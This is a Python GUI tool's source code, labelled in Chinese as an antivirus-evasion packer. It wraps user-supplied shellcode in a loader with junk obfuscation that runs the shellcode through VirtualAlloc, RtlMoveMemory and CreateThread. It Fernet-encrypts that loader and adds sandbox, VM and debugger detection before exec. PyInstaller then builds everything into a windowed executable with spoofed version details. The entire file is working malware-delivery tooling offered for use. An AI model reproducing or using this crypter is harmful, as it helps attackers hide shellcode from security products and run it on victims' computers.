import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext
import os
import shutil
import subprocess
import threading
import sys
import base64
from cryptography.fernet import Fernet
import platform
import webbrowser

SAMPLE_CODE = '''
'''

def generate_encrypted_code(shellcode):
    global SAMPLE_CODE
    SAMPLE_CODE = f'''
def LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph():
    import ctypes
    LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = 'CbhmLDeMefohRNWokyuZCzxqvMxECsVrOojxZiARcpmzjSqymYXJaAqTKHsUxOKJ'
    DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa = 'IjITOhqthddnYHNnzbUAZzbjKiGVYmbydCWIjntqfRXqLZYXqpVnodQPRiscbJQZ'
    rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'bdYZZJmCvzqWRDpnzgwAwpSEKOKsdoPupeDUiYtnJwXfytxxUEDedQYgpakScfnY'
    PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = 'UIkCnpfDoPOiuPKrqYGMMmHYgFEfYVTFFESEgMifBnIyyQRWBzhlOEHeuzQhSZzg'
    if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ:
        for LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj:
        for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
            if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
            elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
            else:
                LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
                for rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj in DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                    if PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT == DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa:
                        rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj = 'PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT'
                    elif rsjUfUAGKYZKVPqEuZWGoSAyBnhXaEQEENfwqjFbhAdltILIwvhzWIcAYExlmraj == PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT:
                        PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT = LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ
                    else:
                        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = PxJkZqjFqnWqhGKcofTlebilLcdNWeKDbICTNurWakAcQLPwMKKjoYTMZDWzxPuT
    else:
        LWWxAWBFxwCBRdTOnGQvtLTerepmwFNYUmYDrVuCjFMuPbAFcELAuUaXqDjGhebJ = DRgFxkRwQmeHeMRDRkCSySGKwjEQmjgETUwsxIQksYpTbjycKaIwFXrrUrxhezwa
        #替换下面的shellcode 为实际的shellcode
    UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt = b"{shellcode}"
    
    ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_uint64
    jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim = ctypes.windll.kernel32.VirtualAlloc(0, len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), 0x3000, 0x40)
    ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), ctypes.create_string_buffer(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt), len(UCjjBnJyOwpJFJutVCrTpxitmbhCzylaZqHcKdULJRZHylXKGAjNMHNeGjMnhXpt))
    hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO = ctypes.windll.kernel32.CreateThread(0, 0, ctypes.c_uint64(jGtarBwIQqxvbUDjfcPpVAbBMENTqyGSNXjYqbBEVFhREVfJDqvtBVxKPmouzyim), 0, 0, 0)
    ctypes.windll.kernel32.WaitForSingleObject(hJbDjwjdnbzeJQXjlgfBFRysdUmTgYFmyYnAptcuwNVYRihSsFKEJyvdRRcuYCfO, -1)
LCYWpIHMJUqsOAuozHZsRgKMQGRVAVmsrXirVCXXSRrxIWarsChpxAoxhKhfBMph()
'''
    print(SAMPLE_CODE)
    key = Fernet.generate_key()
    res1 = "key = b'" + key.decode() + "'"
    f = Fernet(key)
    b64shell = (base64.b64encode(SAMPLE_CODE.encode()))
    encrypted_code = f.encrypt(b64shell)
    res2 = "encrypted_code = b'" + encrypted_code.decode() + "'"
    return res1, res2


class PyInstallerPackager:
    def __init__(self, root):
        self.root = root
        self.setup_window()
        self.create_template_code()
        self.setup_ui()
        self.setup_style()

    def setup_window(self):
        self.root.title("PP免杀打包工具")
        self.root.geometry("900x700")
        self.root.minsize(800, 600)

        # 设置窗口图标
        try:
            if platform.system() == 'Windows':
                self.root.iconbitmap(default=self.resource_path('icon.ico'))
        except:
            pass

    def resource_path(self, relative_path):
        """获取资源的绝对路径"""
        try:
            base_path = sys._MEIPASS
        except Exception:
            base_path = os.path.abspath(".")
        return os.path.join(base_path, relative_path)

    def setup_style(self):
        style = ttk.Style()
        style.configure('TFrame', background='#f0f0f0')
        style.configure('TLabel', background='#f0f0f0', font=('Arial', 10))
        style.configure('TButton', font=('Arial', 10))
        style.configure('TEntry', font=('Arial', 10))
        style.configure('TCombobox', font=('Arial', 10))
        style.configure('Title.TLabel', font=('Arial', 16, 'bold'), foreground='#2c3e50')
        style.configure('Status.TLabel', font=('Arial', 9), foreground='#7f8c8d')
        style.configure('Link.TLabel', font=('Arial', 9), foreground='#3498db', cursor='hand2')

    def create_template_code(self):
        """创建模板代码"""
        self.template_code = '''import base64
import ctypes
import platform
import time
import psutil
import os
import sys
from cryptography.fernet import Fernet

def is_sandboxed():
    if psutil.disk_usage("/").total < (60 * 1024 ** 3):
        return True

    if psutil.virtual_memory().total < (2 * 1024 ** 3):
        return True

    if psutil.cpu_count(logical=False) < 2:
        return True


    manufacturer = platform.uname().machine.lower()
    if any(keyword in manufacturer for keyword in ["vmware", "virtualbox", "kvm", "qemu"]):
        return True

    suspicious_names = ["sandbox", "malware", "test", "admin"]
    if any(name in os.getlogin().lower() for name in suspicious_names):
        return True
    if any(name in platform.node().lower() for name in suspicious_names):
        return True

    if "Sandboxie" in os.getenv("USERDOMAIN", "") or "Sandbox" in os.getenv("USERNAME", ""):
        return True

    if sys.platform == "win32":
        kernel32 = ctypes.windll.kernel32
        if kernel32.IsDebuggerPresent():
            return True

    return False


class SafeLoader:
    def __init__(self, encrypted_code, key):
        self.encrypted_code = encrypted_code
        self.key = key

    def load_and_execute(self):
        if is_sandboxed():
            print("Sandbox detected. Exiting...")
            return

        try:
            f = Fernet(self.key)
            decrypted_code = base64.b64decode(f.decrypt(self.encrypted_code)).decode()
            exec(decrypted_code)
        except Exception as e:
            print(f"Error: {e}")


if __name__ == "__main__":
    start_time = time.time()
    print("hello")
    {key}
    {encrypted_code}
    loader = SafeLoader(encrypted_code, key)
    loader.load_and_execute()
'''

    def setup_ui(self):
        # 主容器
        main_container = ttk.Frame(self.root)
        main_container.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        # 标题栏
        title_frame = ttk.Frame(main_container)
        title_frame.pack(fill=tk.X, pady=(0, 10))

        ttk.Label(title_frame, text="PP免杀打包工具", style='Title.TLabel').pack(side=tk.LEFT)

        # 添加GitHub链接
        github_link = ttk.Label(title_frame, text="GitHub", style='Link.TLabel')
        github_link.pack(side=tk.RIGHT, padx=5)
        github_link.bind("<Button-1>", lambda e: webbrowser.open("https://github.com"))

        # 主内容区
        notebook = ttk.Notebook(main_container)
        notebook.pack(fill=tk.BOTH, expand=True)

        # 代码标签页
        code_tab = ttk.Frame(notebook)
        notebook.add(code_tab, text="Shellcode编辑")

        # 代码编辑区
        code_frame = ttk.LabelFrame(code_tab, text="Shellcode 编辑器", padding=10)
        code_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)

        self.code_text = scrolledtext.ScrolledText(
            code_frame,
            height=15,
            font=('Consolas', 10),
            wrap=tk.NONE
        )
        self.code_text.pack(fill=tk.BOTH, expand=True)
        self.code_text.insert(tk.END, "请在此输入您的shellcode...")

        # 配置标签页
        config_tab = ttk.Frame(notebook)
        notebook.add(config_tab, text="配置选项")

        # 配置选项区
        config_frame = ttk.Frame(config_tab)
        config_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        # 左侧配置
        left_frame = ttk.Frame(config_frame)
        left_frame.pack(side=tk.LEFT, fill=tk.BOTH, expand=True, padx=5)

        # 应用程序信息
        app_info_frame = ttk.LabelFrame(left_frame, text="应用程序信息", padding=10)
        app_info_frame.pack(fill=tk.X, pady=5)

        ttk.Label(app_info_frame, text="应用程序名称:").grid(row=0, column=0, sticky=tk.W, pady=2)
        self.app_name = tk.StringVar(value="MyApp")
        ttk.Entry(app_info_frame, textvariable=self.app_name).grid(row=0, column=1, sticky=tk.EW, pady=2)

        ttk.Label(app_info_frame, text="版本号:").grid(row=1, column=0, sticky=tk.W, pady=2)
        self.app_version = tk.StringVar(value="1.0.0")
        ttk.Entry(app_info_frame, textvariable=self.app_version).grid(row=1, column=1, sticky=tk.EW, pady=2)

        ttk.Label(app_info_frame, text="公司名称:").grid(row=2, column=0, sticky=tk.W, pady=2)
        self.company_name = tk.StringVar()
        ttk.Entry(app_info_frame, textvariable=self.company_name).grid(row=2, column=1, sticky=tk.EW, pady=2)

        # 文件路径
        path_frame = ttk.LabelFrame(left_frame, text="文件路径", padding=10)
        path_frame.pack(fill=tk.X, pady=5)

        ttk.Label(path_frame, text="图标文件:").grid(row=0, column=0, sticky=tk.W, pady=2)
        self.icon_path = tk.StringVar()
        icon_entry = ttk.Entry(path_frame, textvariable=self.icon_path)
        icon_entry.grid(row=0, column=1, sticky=tk.EW, pady=2)
        ttk.Button(path_frame, text="浏览...", command=self.browse_icon, width=8).grid(row=0, column=2, padx=(5, 0))

        ttk.Label(path_frame, text="输出目录:").grid(row=1, column=0, sticky=tk.W, pady=2)
        self.output_path = tk.StringVar(value=os.path.join(os.getcwd(), "dist"))
        output_entry = ttk.Entry(path_frame, textvariable=self.output_path)
        output_entry.grid(row=1, column=1, sticky=tk.EW, pady=2)
        ttk.Button(path_frame, text="浏览...", command=self.browse_output, width=8).grid(row=1, column=2, padx=(5, 0))

        # 右侧配置
        right_frame = ttk.Frame(config_frame)
        right_frame.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True, padx=5)

        # 打包选项
        options_frame = ttk.LabelFrame(right_frame, text="打包选项", padding=10)
        options_frame.pack(fill=tk.BOTH, pady=5)

        self.one_file = tk.BooleanVar(value=True)
        ttk.Checkbutton(options_frame, text="单文件打包 (--onefile)", variable=self.one_file).pack(anchor=tk.W, pady=2)

        self.console = tk.BooleanVar(value=False)
        ttk.Checkbutton(options_frame, text="显示控制台窗口 (--console)", variable=self.console).pack(anchor=tk.W,
                                                                                                      pady=2)

        self.upx = tk.BooleanVar(value=False)
        ttk.Checkbutton(options_frame, text="使用UPX压缩 (--upx-dir)", variable=self.upx).pack(anchor=tk.W, pady=2)

        self.clean_build = tk.BooleanVar(value=True)
        ttk.Checkbutton(options_frame, text="清理构建文件 (--clean)", variable=self.clean_build).pack(anchor=tk.W,
                                                                                                      pady=2)

        self.noconfirm = tk.BooleanVar(value=True)
        ttk.Checkbutton(options_frame, text="不确认覆盖 (--noconfirm)", variable=self.noconfirm).pack(anchor=tk.W,
                                                                                                      pady=2)

        # 高级选项
        adv_frame = ttk.LabelFrame(right_frame, text="高级选项", padding=10)
        adv_frame.pack(fill=tk.BOTH, pady=5)

        ttk.Label(adv_frame, text="UPX目录:").grid(row=0, column=0, sticky=tk.W, pady=2)
        self.upx_dir = tk.StringVar()
        ttk.Entry(adv_frame, textvariable=self.upx_dir).grid(row=0, column=1, sticky=tk.EW, pady=2)
        ttk.Button(adv_frame, text="浏览...", command=self.browse_upx_dir, width=8).grid(row=0, column=2, padx=(5, 0))

        ttk.Label(adv_frame, text="隐藏导入:").grid(row=1, column=0, sticky=tk.W, pady=2)
        self.hidden_imports = tk.StringVar(value="ctypes")
        ttk.Entry(adv_frame, textvariable=self.hidden_imports).grid(row=1, column=1, columnspan=2, sticky=tk.EW, pady=2)

        # 底部按钮和状态栏
        bottom_frame = ttk.Frame(main_container)
        bottom_frame.pack(fill=tk.X, pady=(10, 0))

        self.pack_button = ttk.Button(bottom_frame, text="开始打包", command=self.start_packaging,
                                      style='Accent.TButton')
        self.pack_button.pack(side=tk.LEFT, padx=(0, 10))

        self.progress = ttk.Progressbar(bottom_frame, mode='indeterminate')
        self.progress.pack(side=tk.LEFT, fill=tk.X, expand=True)

        # 日志区域
        log_frame = ttk.LabelFrame(main_container, text="打包日志", padding=10)
        log_frame.pack(fill=tk.BOTH, expand=True, pady=(10, 0))

        self.log_text = scrolledtext.ScrolledText(
            log_frame,
            height=8,
            font=('Consolas', 9),
            wrap=tk.WORD,
            state='normal'
        )
        self.log_text.pack(fill=tk.BOTH, expand=True)
        self.log_message("就绪: 请输入代码并配置打包选项")

        # 状态栏
        status_frame = ttk.Frame(main_container)
        status_frame.pack(fill=tk.X, pady=(5, 0))

        self.status_label = ttk.Label(status_frame, text="就绪", style='Status.TLabel')
        self.status_label.pack(side=tk.LEFT)

        # 配置网格权重
        app_info_frame.columnconfigure(1, weight=1)
        path_frame.columnconfigure(1, weight=1)
        adv_frame.columnconfigure(1, weight=1)

    def browse_icon(self):
        file_path = filedialog.askopenfilename(
            title="选择图标文件",
            filetypes=[("图标文件", "*.ico"), ("所有文件", "*.*")]
        )
        if file_path:
            self.icon_path.set(file_path)

    def browse_output(self):
        dir_path = filedialog.askdirectory(title="选择输出目录")
        if dir_path:
            self.output_path.set(dir_path)

    def browse_upx_dir(self):
        dir_path = filedialog.askdirectory(title="选择UPX目录")
        if dir_path:
            self.upx_dir.set(dir_path)

    def log_message(self, message):
        self.log_text.config(state='normal')
        self.log_text.insert(tk.END, f"{message}\n")
        self.log_text.see(tk.END)
        self.log_text.config(state='disabled')
        self.root.update()

    def start_packaging(self):
        thread = threading.Thread(target=self.package_application)
        thread.daemon = True
        thread.start()


    def package_application(self):
        """执行打包过程"""
        try:
            self.pack_button.config(state='disabled')
            self.progress.start()
            self.status_label.config(text="正在打包...")
            self.log_message("=== 开始打包过程 ===")

            # 获取用户输入
            user_code = self.code_text.get(1.0, tk.END).strip()
            icon_file = self.icon_path.get()
            output_dir = self.output_path.get()
            app_name = self.app_name.get().strip()
            version = self.app_version.get().strip()
            company = self.company_name.get().strip()

            if not app_name:
                app_name = "MyApp"
                self.log_message("警告: 使用默认应用程序名称 'MyApp'")

            if not version:
                version = "1.0.0"
                self.log_message("警告: 使用默认版本号 '1.0.0'")

            # 创建工作目录
            work_dir = os.path.join(os.getcwd(), "temp_build")
            if os.path.exists(work_dir):
                shutil.rmtree(work_dir)
            os.makedirs(work_dir)

            self.log_message(f"创建临时工作目录: {work_dir}")

            # 加密代码
            user_code = user_code.replace('"', '')
            print(user_code)
            user_key, user_encrypted_code = generate_encrypted_code(user_code)
            # 准备模板代码
            print(user_key)
            print(user_encrypted_code)
            final_code = self.template_code.replace("{key}", user_key)
            final_code = final_code.replace("{encrypted_code}", user_encrypted_code)

            # 写入主程序文件
            main_py_path = os.path.join(work_dir, f"{app_name}.py")
            with open(main_py_path, 'w', encoding='utf-8') as f:
                f.write(final_code)

            self.log_message(f"创建主程序文件: {main_py_path}")

            # 构建PyInstaller命令
            cmd = [sys.executable, "-m", "PyInstaller"]

            # 添加基本选项
            if self.one_file.get():
                cmd.append("--onefile")
            else:
                cmd.append("--onedir")

            if not self.console.get():
                cmd.append("--windowed")

            if self.clean_build.get():
                cmd.append("--clean")

            if self.noconfirm.get():
                cmd.append("--noconfirm")

            # 添加隐藏导入
            for imp in self.hidden_imports.get().split(','):
                cmd.extend(["--hidden-import", imp.strip()])

            # 添加图标
            if icon_file and os.path.exists(icon_file):
                cmd.extend(["--icon", icon_file])

            # 添加UPX选项
            if self.upx.get() and self.upx_dir.get():
                cmd.extend(["--upx-dir", self.upx_dir.get()])

            # 添加版本信息
            if version:
                cmd.extend(["--version-file", self.create_version_file(work_dir, app_name, version, company)])

            # 添加路径和名称选项
            cmd.extend(["--name", app_name])
            cmd.extend(["--distpath", output_dir])
            cmd.extend(["--workpath", os.path.join(work_dir, "build")])
            cmd.extend(["--specpath", work_dir])

            # 添加主程序文件
            cmd.append(main_py_path)

            self.log_message("执行PyInstaller命令:")
            self.log_message(" ".join(cmd))

            # 执行打包命令
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                cwd=work_dir,
                encoding='utf-8',
                errors='replace'
            )

            stdout, stderr = process.communicate()

            if stdout:
                for line in stdout.splitlines():
                    self.log_message(line)


            if stderr:
                self.log_message("错误信息:")
                for line in stderr.splitlines():
                    self.log_message(line)

            return_code = process.returncode

            if return_code == 0:
                success_msg = f"打包成功完成!\n输出文件位置: {os.path.join(output_dir, app_name + '.exe')}"
                self.log_message(success_msg)
                self.status_label.config(text="打包完成!")
                messagebox.showinfo("成功", success_msg)
            else:
                error_msg = f"打包失败! 返回码: {return_code}"
                self.log_message(error_msg)
                self.status_label.config(text="打包失败")
                messagebox.showerror("错误", error_msg)

        except Exception as e:
            error_msg = f"发生错误: {str(e)}"
            self.log_message(error_msg)
            self.status_label.config(text="打包出错")
            messagebox.showerror("错误", error_msg)
            import traceback
            traceback.print_exc()

        finally:
            self.progress.stop()
            self.pack_button.config(state='normal')
            self.log_message("=== 打包过程结束 ===")

    def create_version_file(self, work_dir, app_name, version, company):
        """创建版本信息文件"""
        version_info = f"""# UTF-8
#
# For more details about fixed file info 'ffi' see:
# http://msdn.microsoft.com/en-us/library/ms646997.aspx
VSVersionInfo(
  ffi=FixedFileInfo(
    # filevers and prodvers should be always a tuple with four items: (1, 2, 3, 4)
    # Set not needed items to zero 0.
    filevers=({version.split('.')[0]}, {version.split('.')[1]}, {version.split('.')[2]}, 0),
    prodvers=({version.split('.')[0]}, {version.split('.')[1]}, {version.split('.')[2]}, 0),
    # Contains a bitmask that specifies the valid bits 'flags'r
    mask=0x3f,
    # Contains a bitmask that specifies the Boolean attributes of the file.
    flags=0x0,
    # The operating system for which this file was designed.
    # 0x4 - NT and there is no need to change it.
    OS=0x4,
    # The general type of file.
    # 0x1 - the file is an application.
    fileType=0x1,
    # The function of the file.
    # 0x0 - the function is not defined for this fileType
    subtype=0x0,
    # Creation date and time stamp.
    date=(0, 0)
    ),
  kids=[
    StringFileInfo(
      [
      StringTable(
        '040904B0',
        [StringStruct('CompanyName', '{company}'),
        StringStruct('FileDescription', '{app_name}'),
        StringStruct('FileVersion', '{version}'),
        StringStruct('InternalName', '{app_name}'),
        StringStruct('LegalCopyright', 'Copyright ? {company}'),
        StringStruct('OriginalFilename', '{app_name}.exe'),
        StringStruct('ProductName', '{app_name}'),
        StringStruct('ProductVersion', '{version}')])
      ]), 
    VarFileInfo([VarStruct('Translation', [1033, 1200])])
  ]
)
"""
        version_file = os.path.join(work_dir, "version_info.txt")
        with open(version_file, 'w', encoding='utf-8') as f:
            f.write(version_info)

        self.log_message(f"创建版本信息文件: {version_file}")
        return version_file


def main():
    root = tk.Tk()
    try:
        # Windows系统下使用主题
        if platform.system() == 'Windows':
            from ctypes import windll
            windll.shcore.SetProcessDpiAwareness(1)
            root.tk.call('source', 'azure.tcl')
            root.tk.call('set_theme', 'dark')
    except:
        pass

    app = PyInstallerPackager(root)
    root.mainloop()


if __name__ == "__main__":
    main()
